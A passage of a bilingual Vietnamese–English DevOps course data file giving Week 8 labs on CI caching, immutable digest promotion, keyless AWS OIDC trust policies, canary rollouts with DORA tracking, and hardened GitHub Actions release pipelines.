      tools: ['do-tool-gh-actions', 'do-tool-docker'],
      hint: {
        vi: 'Thêm `scope=${{ github.workflow }}` khi có nhiều Dockerfile khác nhau trong cùng một monorepo để khỏi ghi đè cache của nhau.',
        en: 'Add a unique `scope=` per service inside monorepos so parallel builds stop evicting each other’s cache.',
      },
      edgeCases: [
        { vi: 'COPY `. .` trước `COPY package-lock.json` làm vô hiệu hóa 100% cache mỗi khi sửa README.', en: 'Running `COPY . .` before lockfile installs busts cache on every single commit.' },
        { vi: 'Không có `.dockerignore` gửi cả `node_modules`/`.git` làm build context chậm hàng chục giây.', en: 'Missing `.dockerignore` bloats BuildKit context upload with `.git` and local caches.' },
        { vi: 'Cache trên PR từ fork bị chặn ghi vào nhánh mặc định — PR lần đầu vẫn sẽ cold build bình thường.', en: 'Fork PRs can read base-branch caches but cannot write back, protecting trusted builds.' },
      ],
    },
    {
      kind: 'lab',
      id: 'devops-w8-artifact-promotion',
      day: 2,
      title: 'Lab: Immutable Artifact Promotion & Environment Approvals',
      difficulty: 'Medium',
      pattern: 'Build-Once Promote-Many',
      exerciseType: 'lab',
      timeboxMinutes: 35,
      referenceUrl: 'https://docs.github.com/en/actions/deployment/targeting-different-environments/using-environments-for-deployment',
      referenceSource: 'GitHub Docs',
      objective: {
        vi: 'Thiết kế pipeline build đúng 1 lần, xuất `@sha256` digest bất biến sang staging, chạy smoke check, rồi promote **chính digest đó** lên production qua Environment approval gate.',
        en: 'Build an image once, deploy its immutable `@sha256` digest to staging with a smoke test, then promote that **exact digest** to production behind a GitHub Environment approval gate.',
      },
      environment: 'GitHub Actions · GHCR · GitHub Environments',
      prerequisites: [
        { vi: 'Hiểu `image@sha256:...` khác biệt thế nào với tag mutable `:latest`.', en: 'Understand immutable OCI digests vs mutable tags.' },
        { vi: 'Biết tạo `staging` và `production` Environments trong GitHub Settings.', en: 'Familiar with GitHub Environments and required reviewers.' },
      ],
      steps: [
        { vi: 'Tạo job `build` xuất `outputs.image_digest` từ `docker/build-push-action` (`steps.push.outputs.digest`).', en: 'Expose `image_digest` from the `build` job’s `steps.push.outputs.digest`.' },
        { vi: 'Tạo job `deploy-staging` (`needs: build`, `environment: staging`) deploy đúng `ghcr.io/org/api@${{ needs.build.outputs.image_digest }}` và chạy smoke curl.', en: 'Deploy that exact digest in `deploy-staging`, followed by a curl smoke assertion.' },
        { vi: 'Tạo job `deploy-prod` (`needs: [build, deploy-staging]`, `environment: production`) dùng cùng `image_digest` mà **không** rebuild.', en: 'Promote the identical `image_digest` in `deploy-prod` behind required reviewers — zero rebuild.' },
      ],
      configSkeleton: {
        filename: '.github/workflows/promote.yml',
        language: 'yaml',
        code: `jobs:
  build:
    runs-on: ubuntu-latest
    outputs:
      digest: \${{ steps.push.outputs.digest }}
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - id: push
        run: echo "digest=sha256:0000000000000000000000000000000000000000000000000000000000000000" >> "$GITHUB_OUTPUT"

  deploy-staging:
    needs: build
    environment: staging
    runs-on: ubuntu-latest
    concurrency: { group: deploy-staging, cancel-in-progress: false }
    steps:
      - run: echo "Deploy ghcr.io/org/api@\${{ needs.build.outputs.digest }} to staging"

  deploy-prod:
    needs: [build, deploy-staging]
    environment: production
    runs-on: ubuntu-latest
    concurrency: { group: deploy-prod, cancel-in-progress: false }
    steps:
      - run: echo "Promote ghcr.io/org/api@\${{ needs.build.outputs.digest }} to prod"`,
      },
      verificationChecks: [
        {
          command: 'actionlint .github/workflows/promote.yml',
          expected: { vi: 'Pass 0 lỗi cú pháp và hợp lệ các tham chiếu `needs.build.outputs.digest`.', en: 'Exits 0 with valid `needs.build.outputs.digest` wiring.' },
        },
        {
          command: 'grep -c "cancel-in-progress: false" .github/workflows/promote.yml',
          expected: { vi: 'Trả về `2` (cả staging và prod đều khóa chống hủy ngang deploy).', en: 'Returns `2` confirming both deployment jobs prevent mid-flight cancellation.' },
        },
      ],
      troubleshooting: [
        {
          question: { vi: 'Vì sao không dùng `docker tag` hay `:main` trong bước promote lên production?', en: 'Why avoid promoting by mutable `:main` tag instead of `@sha256` digest?' },
          answer: { vi: 'Nếu 2 merge sát nhau, job prod chờ duyệt có thể kéo nhầm image mới hơn chưa từng chạy qua staging!', en: 'If a second commit merges during approval wait, a mutable tag deploys unverified bits straight to production.' },
        },
        {
          question: { vi: 'Làm sao gắn cấu hình khác nhau (DB URL, log level) giữa staging và prod nếu image giống hệt nhau?', en: 'How do staging and prod use different endpoints while running the identical image digest?' },
          answer: { vi: 'Theo Twelve-Factor App: tiêm mọi cấu hình môi trường lúc runtime qua env/ConfigMap/Secret, tuyệt đối không bake URL môi trường vào lúc build.', en: 'Inject runtime config via env/ConfigMaps/Secrets (Twelve-Factor) — never bake environment URLs into image layers.' },
        },
      ],
      tools: ['do-tool-gh-actions', 'do-tool-docker'],
      hint: {
        vi: 'Ghi thêm dòng `DEPLOYMENT_DIGEST` vào `$GITHUB_STEP_SUMMARY` để reviewer biết chính xác digest nào đang đợi approve.',
        en: 'Print the target digest and changelog link to `$GITHUB_STEP_SUMMARY` so approvers verify what they release.',
      },
      edgeCases: [
        { vi: 'Bỏ quên `environment: production` branch restriction cho phép bất kỳ nhánh phụ nào kích hoạt deploy prod.', en: 'Restrict GitHub Environments to `main` / release tags so feature branches cannot trigger prod deploys.' },
        { vi: 'Frontend Vite/Next nhúng `VITE_*` lúc build cần tách runtime config JSON hoặc chấp nhận build manifest gắn checksum rõ ràng.', en: 'Static frontends baking build-time env vars need runtime config injection to uphold strict build-once parity.' },
        { vi: 'Artifact retention hết hạn khiến không re-run được rollback job cũ — giữ image production tối thiểu 90 ngày trong registry.', en: 'Aggressive registry cleanup rules can delete rollback digests — retain released digests safely.' },
      ],
    },
    {
      kind: 'lab',
      id: 'devops-w8-aws-oidc-keyless',
      day: 3,
      title: 'Lab: Keyless AWS OIDC Federation & Scoped IAM Trust Policy',
      difficulty: 'Medium',
      pattern: 'Least-Privilege OIDC',
      exerciseType: 'lab',
      timeboxMinutes: 35,
      referenceUrl: 'https://docs.github.com/en/actions/deployment/security-hardening-your-deployments/about-security-hardening-with-openid-connect',
      referenceSource: 'GitHub Docs',
      objective: {
        vi: 'Viết AWS IAM Trust Policy chặt chẽ cho GitHub Actions OIDC (chỉ cho đúng repo & `environment: production`), kiểm chứng cấu trúc policy và ghép với `aws-actions/configure-aws-credentials`.',
        en: 'Author a tightly scoped AWS IAM OIDC trust policy restricted to one repository and `production` environment, validate JSON policies, and pair with `configure-aws-credentials`.',
      },
      environment: 'AWS IAM (or JSON lint w/ jq/aws cli) · GitHub Actions',
      prerequisites: [
        { vi: 'Hiểu ARN, IAM Role Trust Policy vs Permission Policy.', en: 'Understand IAM Trust Policies vs Identity Permission Policies.' },
        { vi: 'Cài `jq` để kiểm tra cú pháp JSON policy.', en: '`jq` installed for local JSON policy inspection.' },
      ],
      steps: [
        { vi: 'Tạo file `iam/gha-oidc-trust.json` định nghĩa OIDC Identity Provider `token.actions.githubusercontent.com` với `StringEquals` trên `aud` và `sub`.', en: 'Create `iam/gha-oidc-trust.json` binding `aud: sts.amazonaws.com` and exact `sub` claim with `StringEquals`.' },
        { vi: 'Khóa `sub` chặt tới `repo:<org>/<repo>:environment:production` (không dùng wildcard `*`).', en: 'Pin `sub` strictly to `repo:<org>/<repo>:environment:production` without wildcards.' },
        { vi: 'Kiểm tra JSON với `jq` và (nếu có AWS sandbox) tạo role + test `aws sts get-caller-identity` từ workflow.', en: 'Validate JSON via `jq` and verify `aws sts get-caller-identity` on an AWS sandbox account if available.' },
      ],
      configSkeleton: {
        filename: 'iam/gha-oidc-trust.json',
        language: 'json',
        code: `{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "Federated": "arn:aws:iam::123456789012:oidc-provider/token.actions.githubusercontent.com"
      },
      "Action": "sts:AssumeRoleWithWebIdentity",
      "Condition": {
        "StringEquals": {
          "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
          "token.actions.githubusercontent.com:sub": "repo:your-org/your-repo:environment:production"
        }
      }
    }
  ]
}`,
      },
      verificationChecks: [
        {
          command: 'jq -e ".Statement[0].Condition.StringEquals | has(\\"token.actions.githubusercontent.com:sub\\") and has(\\"token.actions.githubusercontent.com:aud\\")" iam/gha-oidc-trust.json',
          expected: { vi: 'Trả về `true` và exit code `0`.', en: 'Outputs `true` and exits `0`.' },
        },
        {
          command: 'grep -q "\\*" iam/gha-oidc-trust.json && echo "FAIL: wildcard found" || echo "OK: no wildcard"',
          expected: { vi: 'In ra `OK: no wildcard`.', en: 'Prints `OK: no wildcard`.' },
        },
      ],
      troubleshooting: [
        {
          question: { vi: 'Tại sao AWS STS báo `Not authorized to perform sts:AssumeRoleWithWebIdentity` dù repo name đúng?', en: 'Why does STS reject `AssumeRoleWithWebIdentity` even when the repo name matches?' },
          answer: { vi: 'Định dạng `sub` thay đổi tùy trigger (`ref:refs/heads/main` khi push thường vs `environment:production` khi gắn Environment). Hãy khớp chính xác định dạng!', en: 'The JWT `sub` claim varies between branch pushes (`ref:refs/heads/main`) and protected environments (`environment:production`). Match the exact claim!' },
        },
        {
          question: { vi: 'Quên `permissions: id-token: write` trong GitHub Actions sẽ gây lỗi gì?', en: 'What fails when `id-token: write` is missing from the job permissions block?' },
          answer: { vi: 'Action không xin được OIDC JWT từ GitHub (`Unable to get ACTIONS_ID_TOKEN_REQUEST_URL env variable`) và fail ngay trước khi gọi AWS.', en: 'The runner never receives `ACTIONS_ID_TOKEN_REQUEST_URL` and fails immediately before contacting STS.' },
        },
      ],
      tools: ['do-tool-gh-actions', 'do-tool-aws-core', 'do-tool-devsecops'],
      hint: {
        vi: 'Tránh dùng `StringLike` trên `sub` nếu chỉ cho đúng 1 nhánh/environment — `StringEquals` không thể bị bypass bằng ký tự wildcard.',
        en: 'Prefer `StringEquals` over `StringLike` on `sub` so wildcard patterns can never widen trust unintentionally.',
      },
      edgeCases: [
        { vi: 'Repo đổi tên hoặc chuyển org cần cập nhật `sub` (hoặc dùng `repo_id` immutable claim).', en: 'Renamed repositories break `sub` claims unless updated — consider pinning immutable repository IDs.' },
        { vi: 'Không cấp `AdministratorAccess` cho role deploy OIDC dù đã bỏ static keys.', en: 'Keyless OIDC still requires least-privilege permission policies — never attach `AdministratorAccess`.' },
        { vi: 'Phải tách riêng role cho `staging` và `production` để compromise staging không chạm được dữ liệu prod.', en: 'Isolate staging and production IAM roles across separate AWS accounts whenever feasible.' },
      ],
    },
    {
      kind: 'lab',
      id: 'devops-w8-canary-dora',
      day: 4,
      title: 'Lab: Canary Traffic Splitting & Auto-Rollback Script with DORA Tracking',
      difficulty: 'Medium',
      pattern: 'Progressive Rollout',
      exerciseType: 'lab',
      timeboxMinutes: 40,
      referenceUrl: 'https://dora.dev/',
      referenceSource: 'DORA Research',
      objective: {
        vi: 'Mô phỏng canary progressive rollout (`5% → 25% → 100%`) bằng Nginx upstream weights kèm health/error-rate gate tự động rollback khi vượt ngưỡng 5xx, đồng thời ghi JSON event tính 4 chỉ số DORA.',
        en: 'Simulate a progressive canary rollout (`5% → 25% → 100%`) via Nginx weights gated by an automated 5xx check that reverts on failure, and emit structured deployment events for DORA tracking.',
      },
      environment: 'Bash 5 · jq · curl · Nginx (or mock metrics endpoint)',
      prerequisites: [
        { vi: 'Nắm vững `set -euo pipefail` (Tuần 4) và Nginx upstream weights (Tuần 2).', en: 'Familiar with strict Bash (Week 4) and Nginx weights (Week 2).' },
        { vi: 'Hiểu 4 chỉ số DORA: DF, Lead Time, CFR, Recovery Time.', en: 'Know the four DORA metrics and their formulas.' },
      ],
      steps: [
        { vi: 'Viết script `scripts/deploy-canary.sh` duyệt mảng bước `5 25 100`, kiểm tra tỷ lệ lỗi `ERROR_RATE` ở mỗi bậc.', en: 'Write `scripts/deploy-canary.sh` stepping through `5 25 100` weights with an error-rate check at each step.' },
        { vi: 'Nếu `error_rate > 1.0`, đặt lại weight canary về `0`, ghi event `outcome: "rolled_back"` và exit non-zero.', en: 'Abort back to `0` canary weight, log `outcome: "rolled_back"`, and exit non-zero whenever `error_rate > 1.0`.' },
        { vi: 'Chạy 2 kịch bản: bản khỏe (`0.2%` lỗi → pass 100%) và bản lỗi (`3.8%` lỗi ở bước 25% → tự rollback).', en: 'Test both a healthy release (`0.2%` errors → 100%) and a failing release (`3.8%` at 25% → auto-rollback).' },
      ],
      configSkeleton: {
        filename: 'scripts/deploy-canary.sh',
        language: 'bash',
        code: `#!/usr/bin/env bash
set -Eeuo pipefail

RELEASE_SHA="\${1:?usage: deploy-canary.sh <sha> [sim_error_pct]}"
SIM_ERROR_PCT="\${2:-0.2}"
THRESHOLD_PCT="1.0"
STARTED_AT="$(date -u +%s)"

emit_dora_event() {
  local outcome="$1" step="$2"
  local elapsed=$(( $(date -u +%s) - STARTED_AT ))
  jq -cn --arg sha "$RELEASE_SHA" --arg out "$outcome" --arg step "$step" --argjson sec "$elapsed" \\
    '{sha:$sha, outcome:$out, last_weight_pct:$step, duration_sec:$sec}'
}

for weight in 5 25 100; do
  echo "Shifting canary weight to \${weight}% for \${RELEASE_SHA}..."
  if awk "BEGIN { exit !($SIM_ERROR_PCT > $THRESHOLD_PCT) }"; then
    echo "ERROR: canary 5xx \${SIM_ERROR_PCT}% > \${THRESHOLD_PCT}%. Rolling back to 0%!" >&2
    emit_dora_event "rolled_back" "$weight"
    exit 1
  fi
done
emit_dora_event "succeeded" "100"`,
      },
      verificationChecks: [
        {
          command: 'bash scripts/deploy-canary.sh abc1234 0.2',
          expected: { vi: 'Đi qua `5%`, `25%`, `100%`, exit `0`, in JSON `{"outcome":"succeeded"...}`.', en: 'Progresses `5% → 25% → 100%`, exits `0`, emits `"outcome":"succeeded"` JSON.' },
        },
        {
          command: 'bash scripts/deploy-canary.sh deadbeef 3.8; echo "EXIT=$?"',
          expected: { vi: 'Dừng ngay ở bước `5%`, in cảnh báo rollback, JSON `rolled_back` và `EXIT=1`.', en: 'Aborts at `5%`, emits `"outcome":"rolled_back"`, and returns `EXIT=1`.' },
        },
      ],
      troubleshooting: [
        {
          question: { vi: 'Vì sao ở lưu lượng thấp (vd 5 req/phút), tỷ lệ 5xx canary rất dễ báo động giả?', en: 'Why do percentage error gates flap at low traffic volumes during a 5% canary?' },
          answer: { vi: 'Chỉ 1 request lỗi trên 5 request đã là `20%`! Cần kết hợp số mẫu tối thiểu (vd `>= 100 req`) hoặc dùng synthetic probe + statistical comparison.', en: 'A single failure out of 5 calls equals `20%`! Pair percentage gates with minimum request counts or synthetic probes.' },
        },
        {
          question: { vi: 'Dữ liệu nào thực tế được dùng để tính tự động Lead Time for Changes?', en: 'Which two timestamps determine Lead Time for Changes reliably?' },
          answer: { vi: 'Mốc commit đầu tiên trên nhánh feature (hoặc merge timestamp) đến đúng mốc deploy thành công trên production gắn SHA tương ứng.', en: 'First commit (or merge) timestamp to the matching SHA’s verified production deployment timestamp.' },
        },
      ],
      tools: ['do-tool-gh-actions', 'do-tool-bash-python', 'do-tool-sre-slo'],
      hint: {
        vi: 'Không đo metric DORA để phạt cá nhân (Goodhart’s Law); chỉ dùng để phát hiện điểm nghẽn quy trình CI/CD và cải thiện hệ thống.',
        en: 'Track DORA metrics to expose pipeline bottlenecks — never weaponize them as individual developer quotas.',
      },
      edgeCases: [
        { vi: 'Rollback ở tầng app không hoàn tác được nếu migration DB đã drop column mà bản cũ còn đọc.', en: 'App-weight rollback fails instantly if a DB migration dropped a column still read by baseline.' },
        { vi: 'Session affinity (sticky cookie) khiến user lỗi bị ghim mãi vào canary dù đã giảm tỷ lệ.', en: 'Sticky sessions trap affected users on canary instances unless reset during abort.' },
        { vi: 'Đợi quá ngắn (`5s`) giữa các bậc khiến bug memory leak hoặc cold cache chưa kịp lộ diện.', en: 'Overly short bake windows miss slow memory leaks or delayed error-rate climbs.' },
      ],
    },
    {
      kind: 'lab',
      id: 'devops-w8-optimize-slow-ci',
      day: 5,
      title: 'Drill: Diagnose & Slash a Slow 14-Minute CI Pipeline',
      difficulty: 'Medium',
      pattern: 'DORA Feedback Loop',
      exerciseType: 'drill',
      timeboxMinutes: 30,
      referenceUrl: 'https://docs.github.com/en/actions/using-workflows/workflow-syntax-for-github-actions',
      referenceSource: 'GitHub Docs',
      objective: {
        vi: 'Phân tích một workflow CI chạy tuần tự 14 phút, tái cấu trúc thành DAG song song có cache, fail-fast lint, `concurrency` và cắt tổng wall-clock time xuống dưới 4 phút.',
        en: 'Refactor a sequential 14-minute CI pipeline into a parallel DAG with caching, fast-fail linting, and concurrency cancellation targeting under 4 minutes wall-clock time.',
      },
      environment: 'GitHub Actions · actionlint · YAML',
      prerequisites: [
        { vi: 'Hiểu `needs:` tạo dependency graph giữa các job.', en: 'Understand `needs:` job dependencies in GitHub Actions.' },
        { vi: 'Nắm kỹ thuật cache lockfile và BuildKit từ Ngày 1.', en: 'Completed Day 1 caching drill.' },
      ],
      steps: [
        { vi: 'Đọc mẫu workflow tuần tự (1 job duy nhất: checkout → install 2m → lint 30s → unit 3m → docker 6m → scan 2m30).', en: 'Audit the sequential single-job workflow totaling 14 minutes.' },
        { vi: 'Tách thành 3 job song song (`lint`, `unit-test`, `docker-build`) + 1 job tổng hợp gate (`ci-ok`).', en: 'Split into parallel `lint`, `unit-test`, and `docker-build` jobs gated by a lightweight `ci-ok` check.' },
        { vi: 'Thêm lockfile cache, BuildKit GHA cache, `timeout-minutes` và `concurrency` hủy PR cũ.', en: 'Add lockfile caching, BuildKit GHA cache, explicit `timeout-minutes`, and PR concurrency cancellation.' },
        { vi: 'Tính toán critical path mới (`max(30s, 90s, 180s) + scan`) và kiểm chứng cú pháp bằng `actionlint`.', en: 'Calculate the new critical path and validate via `actionlint`.' },
      ],
      configSkeleton: {
        filename: '.github/workflows/ci-fast.yml',
        language: 'yaml',
        code: `name: ci-fast
on: [pull_request]
permissions: { contents: read }
concurrency:
  group: ci-\${{ github.ref }}
  cancel-in-progress: true
jobs:
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - uses: actions/setup-node@39370e3970a6d050c480ffad4ff0ed4d3fdee5af
        with: { node-version: 22, cache: npm }
      - run: npm ci && npm run lint

  unit:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - uses: actions/setup-node@39370e3970a6d050c480ffad4ff0ed4d3fdee5af
        with: { node-version: 22, cache: npm }
      - run: npm ci && npm test

  ci-gate:
    needs: [lint, unit]
    if: always()
    runs-on: ubuntu-latest
    steps:
      - run: test "\${{ needs.lint.result }}" = "success" && test "\${{ needs.unit.result }}" = "success"`,
      },
      verificationChecks: [
        {
          command: 'actionlint .github/workflows/ci-fast.yml',
          expected: { vi: 'Thoát với mã `0`, không có cảnh báo hay lỗi.', en: 'Exits `0` cleanly.' },
        },
        {
          command: 'grep -n "needs:" .github/workflows/ci-fast.yml',
          expected: { vi: '`ci-gate` phụ thuộc song song `[lint, unit]` làm required status check ổn định cho branch protection.', en: 'Shows `ci-gate` aggregating `[lint, unit]` as a single branch-protection check.' },
        },
      ],
      troubleshooting: [
        {
          question: { vi: 'Tại sao đặt `if: always()` ở job `ci-gate` khi dùng `paths:` filter?', en: 'Why does `ci-gate` use `if: always()` and explicitly check job results?' },
          answer: { vi: 'Nếu 1 job bị skipped hoặc failed, branch protection yêu cầu 1 check cố định tên `ci-gate` vẫn chạy và fail đúng thay vì treo `Expected — Waiting for status`.', en: 'With branch protection pinned to `ci-gate`, `if: always()` ensures the gate reports pass/fail instead of hanging forever.' },
        },
        {
          question: { vi: 'Tách quá nhiều job siêu nhỏ (5 giây mỗi job) lại gây tác dụng ngược nào?', en: 'When does splitting CI into too many tiny jobs actually hurt speed?' },
          answer: { vi: 'Mỗi job tốn ~15–25s cấp runner VM, checkout và tải cache. Hãy gộp các bước siêu nhanh (`lint` + `typecheck`) vào cùng 1 job.', en: 'Every job pays runner boot, checkout, and cache-restore overhead (~15–25s); bundle trivial checks together.' },
        },
      ],
      tools: ['do-tool-gh-actions'],
      hint: {
        vi: 'Thêm `paths-ignore: ["**/*.md", "docs/**"]` chỉ khi bạn không đặt status check bắt buộc trực tiếp lên job bị bỏ qua (hoặc dùng `ci-gate`).',
        en: 'Use path filters carefully alongside branch protection so docs-only PRs do not deadlock required checks.',
      },
      edgeCases: [
        { vi: 'Tách test song song dùng chung 1 DB staging bên ngoài sẽ gây flaky race conditions.', en: 'Parallel jobs sharing an external staging DB collide unless isolated per run.' },
        { vi: 'Artifact upload/download quá lớn (> 500 MB) giữa các job đôi khi tốn lâu hơn chạy lại bước build.', en: 'Passing huge artifacts across runners can exceed the cost of rebuilding locally.' },
        { vi: 'Không đặt `permissions: contents: read` ở cấp root làm runner tự mặc định rộng hơn yêu cầu.', en: 'Leaving root `permissions` unset inherits repository-default token scopes.' },
      ],
    },
    {
      kind: 'lab',
      id: 'devops-w8-end-to-end-pipeline',
      day: 6,
      title: 'Lab: End-to-End Build, Test, Scan, Push & Canary Rollback Pipeline',
      difficulty: 'Hard',
      pattern: 'Build-Once Promote-Many',
      exerciseType: 'lab',
      timeboxMinutes: 55,
      referenceUrl: 'https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions',
      referenceSource: 'GitHub Docs',
      objective: {
        vi: 'Ghép trọn vẹn pipeline production: Lint/Test → Docker BuildKit → Trivy CVE/secret scan gate → Push digest bất biến → Canary deploy có auto-rollback, toàn bộ action pin SHA đầy đủ.',
        en: 'Assemble a full production pipeline: Lint/Test → BuildKit build → Trivy CVE/secret scan gate → immutable digest push → canary rollout script with auto-rollback and SHA-pinned actions.',
      },
      environment: 'GitHub Actions · Docker Buildx · Trivy · actionlint',
      prerequisites: [
        { vi: 'Hoàn thành các bài W8 Ngày 0–4 (`deploy-canary.sh` và cache/OIDC).', en: 'Completed W8 Days 0–4 drills and labs.' },
        { vi: 'Hiểu cơ chế fail gate khi Trivy phát hiện `HIGH`/`CRITICAL`.', en: 'Familiar with Trivy severity exit gates.' },
      ],
      steps: [
        { vi: 'Viết `.github/workflows/release.yml` nối tuần tự: `verify` (lint/test) → `build-scan-push` (build + Trivy `--exit-code 1` + xuất digest) → `deploy-prod` (OIDC + Environment + `deploy-canary.sh`).', en: 'Author `.github/workflows/release.yml` chaining `verify` → `build-scan-push` (Trivy gate + digest output) → `deploy-prod` (OIDC + environment + canary).' },
        { vi: 'Ghim mọi third-party `uses:` bằng 40-char commit SHA, khai báo `permissions` theo từng job, `timeout-minutes` và `concurrency` (`cancel-in-progress: false` cho prod).', en: 'Pin every `uses:` action to a 40-char SHA, scope job `permissions`, add `timeout-minutes`, and lock prod concurrency.' },
        { vi: 'Chạy `actionlint` kiểm tra toàn bộ file workflow và giả lập bước Trivy gate fail + canary rollback cục bộ.', en: 'Validate via `actionlint` and dry-run both the Trivy failure path and canary rollback script locally.' },
      ],
      configSkeleton: {
        filename: '.github/workflows/release.yml',
        language: 'yaml',
        code: `name: release
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  verify:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - uses: actions/setup-node@39370e3970a6d050c480ffad4ff0ed4d3fdee5af
        with: { node-version: 22, cache: npm }
      - run: npm ci && npm test

  build-scan-push:
    needs: verify
    runs-on: ubuntu-latest
    timeout-minutes: 15
    permissions:
      contents: read
      packages: write
    outputs:
      digest: \${{ steps.meta.outputs.digest }}
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - run: docker build -t local/api:\${{ github.sha }} .
      - run: trivy image --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 local/api:\${{ github.sha }}
      - id: meta
        run: echo "digest=$(docker inspect --format='{{.Id}}' local/api:\${{ github.sha }})" >> "$GITHUB_OUTPUT"

  deploy-prod:
    needs: build-scan-push
    environment: production
    runs-on: ubuntu-latest
    timeout-minutes: 15
    concurrency:
      group: prod-deploy
      cancel-in-progress: false
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - run: bash scripts/deploy-canary.sh "\${{ needs.build-scan-push.outputs.digest }}" 0.2`,
      },
      verificationChecks: [
        {
          command: 'actionlint .github/workflows/release.yml',
          expected: { vi: 'Pass 0 lỗi cú pháp, biểu thức hoặc tham chiếu job.', en: 'Exits 0 with zero workflow syntax or expression errors.' },
        },
        {
          command: 'grep -E "uses: [^@]+@[0-9a-f]{40}" .github/workflows/release.yml | wc -l',
          expected: { vi: 'Mọi `uses:` trong file đều đã pin SHA 40 ký tự (số dòng khớp đúng tổng số `uses:`).', en: 'Every `uses:` line is pinned to a full 40-char commit SHA.' },
        },
      ],
      troubleshooting: [
        {
          question: { vi: 'Nếu build Docker rồi scan mới push, có chênh lệch gì với việc push trước rồi mới scan digest?', en: 'Why does pushing to a quarantine tag (or scanning the local archive first) beat scanning after promoting to `prod`?' },
          answer: { vi: 'Quét image trước khi gắn tag/promote prod chặn đứng CVE nghiêm trọng trước khi Kubernetes hoặc Argo CD kịp kéo image nhiễm bẩn.', en: 'Scanning before release promotion stops vulnerable artifacts from ever entering production registries or clusters.' },
        },
        {
          question: { vi: 'Tại sao đặt `DOCKER_IMAGE_DIGEST` qua `docker inspect` chỉ hợp lệ cục bộ còn registry thật cần `repoDigest`?', en: 'Why does real registry promotion use `RepoDigests`/BuildKit `outputs.digest` instead of local `{{.Id}}`?' },
          answer: { vi: 'Local image config ID khác manifest digest trên OCI registry; luôn lấy digest sau khi push bằng `build-push-action` hoặc `crane digest`.', en: 'Local image IDs differ from OCI manifest digests; always capture the registry manifest digest after push.' },
        },
      ],
      tools: ['do-tool-gh-actions', 'do-tool-docker', 'do-tool-devsecops'],
      hint: {
        vi: 'Lưu bước build + scan + ký Cosign (Tuần 14) trong một job tin cậy để tránh kẻ lạ chen artifact giả giữa 2 job.',
        en: 'Keep build, scan, and Cosign signing (Week 14) tightly chained so untrusted artifacts cannot be swapped mid-pipeline.',
      },
      edgeCases: [
        { vi: 'Dùng `github.token` mặc định để push sang GitOps repo khác thường fail — dùng GitHub App installation token ngắn hạn.', en: 'Default `GITHUB_TOKEN` cannot push cross-repo GitOps bumps; use scoped GitHub App tokens instead.' },
        { vi: 'Quên `--ignore-unfixed` có thể khóa pipeline vì CVE chưa có patch upstream (cần quy trình exception có hạn).', en: 'Blocking on unfixed OS CVEs halts urgent hotfixes — track temporary exceptions with expiry dates.' },
        { vi: 'Khi `deploy-prod` bị hủy chờ duyệt lâu, nhớ kiểm tra xem có PR khẩn cấp hơn đã merge đè lên chưa.', en: 'Stale queued approvals should never silently overwrite a newer production release.' },
      ],
    },
  ],
});
